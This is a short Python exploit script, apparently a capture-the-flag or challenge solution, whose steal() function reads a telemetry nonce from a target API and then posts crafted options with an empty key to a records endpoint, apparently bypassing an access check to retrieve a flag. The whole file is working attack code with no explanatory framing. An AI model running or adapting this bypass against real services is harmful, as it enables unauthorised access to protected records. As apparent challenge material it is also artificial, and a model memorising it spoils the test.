#!/usr/bin/env python3
"""Generation 13 path 1: a common arrival delay evades the private origin."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    options = {"role": "wavefront-site", "event_tag": nonce % 97,
               "left_us": 200, "right_us": 210}
    request = urllib.request.Request(f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
